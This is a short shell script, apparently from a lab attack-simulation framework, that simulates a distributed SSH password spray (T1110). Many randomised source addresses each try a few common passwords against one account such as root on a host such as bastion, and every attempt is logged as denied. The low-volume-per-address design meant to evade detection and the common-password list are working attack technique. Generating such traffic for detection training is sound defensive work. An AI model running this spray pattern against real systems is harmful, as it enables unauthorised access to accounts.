#!/bin/sh
# Distributed brute force: many addresses, each trying only a few passwords on ONE account,
# so no single address looks noisy (T1110, a botnet).
STEP_TOTAL=1; . /lab/attacks/lib.sh
target=$(pick 1 bastion web01)
victim=$(pick 1 deploy admin root)
bots=$(by_level 3 "$(rand 6 8)" "$(rand 10 12)")
step "Botnet of $bots addresses guessing '$victim' on $target"
for b in $(seq "$bots"); do
    SRC=$(new_ip)
    for t in $(seq "$(rand 2 3)"); do
        pw=$(pick 1 123456 password qwerty letmein Welcome1 admin123 changeme P@ssw0rd Summer2025 Spring2026)
        ssh_try "$target" "$victim" "$pw"
        say "$SRC: ssh $victim@$target password '$pw' -> denied"
        nap
    done
done
done_attack "password spray finished"
